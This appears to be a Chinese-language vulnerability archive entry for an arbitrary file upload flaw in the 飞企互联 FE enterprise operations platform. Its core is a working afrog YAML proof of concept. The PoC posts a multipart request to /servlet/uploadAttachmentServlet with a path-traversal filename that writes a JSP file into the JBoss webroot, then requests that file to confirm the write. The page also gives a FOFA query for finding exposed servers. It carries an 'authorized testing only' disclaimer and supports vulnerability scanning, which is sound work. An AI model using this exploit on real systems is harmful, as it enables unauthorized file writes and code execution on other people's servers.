---
title: 'feiqi-uploadattachmentservlet-fileupload: 飞企互联-FE企业运营管理平台uploadAttachmentServlet接口存在任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: 飞企互联
product: feiqi-uploadattachmentservlet-fileupload
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/feiqi-uploadattachmentservlet-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/cpulslo2MjqsrbREfIPcFQBnKaFs7paENTbQlGHxCN8IlH94Ma9bqD3pGtT-8T3oe7KfQfEkX7i8yVl56p5OdwL-5ENUWLPsOIXzmvJN5-fd4YHLcSNO-TaxOgSAYccMcRgeYps5RHCWkKKnPwPfPKFUjRy99KsfDvPe5pSbjmZR3OHhHfB_v7MIVMOl6c7JyEWdzQZ8
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E9%A3%9E%E4%BC%81%E4%BA%92%E8%81%94/%E9%A3%9E%E4%BC%81%E4%BA%92%E8%81%94-FE%E4%BC%81%E4%B8%9A%E8%BF%90%E8%90%A5%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0uploadAttachmentServlet%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_36618918/article/details/136942769
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%A3%9E%E4%BC%81%E4%BA%92%E8%81%94/%E9%A3%9E%E4%BC%81%E4%BA%92%E8%81%94FE%E4%BC%81%E4%B8%9A%E8%BF%90%E8%90%A5%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0uploadAttachmentServlet%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://cn-sec.com/archives/2619541.html
- https://blog.csdn.net/m0_60567881/article/details/137697126
- https://blog.csdn.net/qq_40550150/article/details/137015177
- https://www.ddpoc.com/DVB-2024-6517.html
- https://cn-sec.com/archives/2958894.html
- https://cloud.tencent.com/developer/article/2479742
---

# feiqi-uploadattachmentservlet-fileupload: 飞企互联-FE企业运营管理平台uploadAttachmentServlet接口存在任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/cpulslo2MjqsrbREfIPcFQBnKaFs7paENTbQlGHxCN8IlH94Ma9bqD3pGtT-8T3oe7KfQfEkX7i8yVl56p5OdwL-5ENUWLPsOIXzmvJN5-fd4YHLcSNO-TaxOgSAYccMcRgeYps5RHCWkKKnPwPfPKFUjRy99KsfDvPe5pSbjmZR3OHhHfB_v7MIVMOl6c7JyEWdzQZ8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：feiqi-uploadattachmentservlet-fileupload
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

飞企互联-FE企业运营管理平台fofa: body="/login/indexPicXml_valid.jsp?p="

## PoC

```yaml
id: feiqi-uploadattachmentservlet-fileupload

info:
  name: 飞企互联-FE企业运营管理平台uploadAttachmentServlet接口存在任意文件上传漏洞
  author: zan8in
  severity: critical
  verified: true
  description: |-
    飞企互联-FE企业运营管理平台
    fofa: body="/login/indexPicXml_valid.jsp?p="
  reference:
    - https://mp.weixin.qq.com/s/E60gLWTZlEBgBRts0oNI-A
  tags: feiqi,fileupload
  created: 2024/03/29

set:
  randstr: randomLowercase(6)
  randbody: randomLowercase(32)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /servlet/uploadAttachmentServlet
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"uploadFile\"; filename=\"../../../../../jboss/web/fe.war/{{randstr}}.jsp\"\r\n\
        Content-Type: text/plain\r\n\
        \r\n\
        {{randbody}}\r\n\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"json\"\r\n\
        \r\n\
        {\"iq\":{\"query\":{\"UpdateType\":\"mail\"}}}\r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 200 && response.body.bcontains(b'"guid":')  && response.body.bcontains(b'"errorMessage":')
  r1:
    request:
      method: GET
      path: /{{randstr}}.jsp;
    expression: response.status == 200 && response.body.bcontains(bytes(randbody))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_feiqi-uploadattachmentservlet-fileupload-飞企互联-fe企业运营管理平台uploadattachmentservlet接口存在任意文件上传漏.yaml`](../../pocs/2025/2025_feiqi-uploadattachmentservlet-fileupload-飞企互联-fe企业运营管理平台uploadattachmentservlet接口存在任意文件上传漏.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/feiqi-uploadattachmentservlet-fileupload.yaml
- https://github.com/adysec/POC/blob/main/wpoc/%E9%A3%9E%E4%BC%81%E4%BA%92%E8%81%94/%E9%A3%9E%E4%BC%81%E4%BA%92%E8%81%94-FE%E4%BC%81%E4%B8%9A%E8%BF%90%E8%90%A5%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0uploadAttachmentServlet%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_36618918/article/details/136942769
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%A3%9E%E4%BC%81%E4%BA%92%E8%81%94/%E9%A3%9E%E4%BC%81%E4%BA%92%E8%81%94FE%E4%BC%81%E4%B8%9A%E8%BF%90%E8%90%A5%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0uploadAttachmentServlet%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://cn-sec.com/archives/2619541.html
- https://blog.csdn.net/m0_60567881/article/details/137697126
- https://blog.csdn.net/qq_40550150/article/details/137015177
- https://www.ddpoc.com/DVB-2024-6517.html
- https://cn-sec.com/archives/2958894.html
- https://cloud.tencent.com/developer/article/2479742
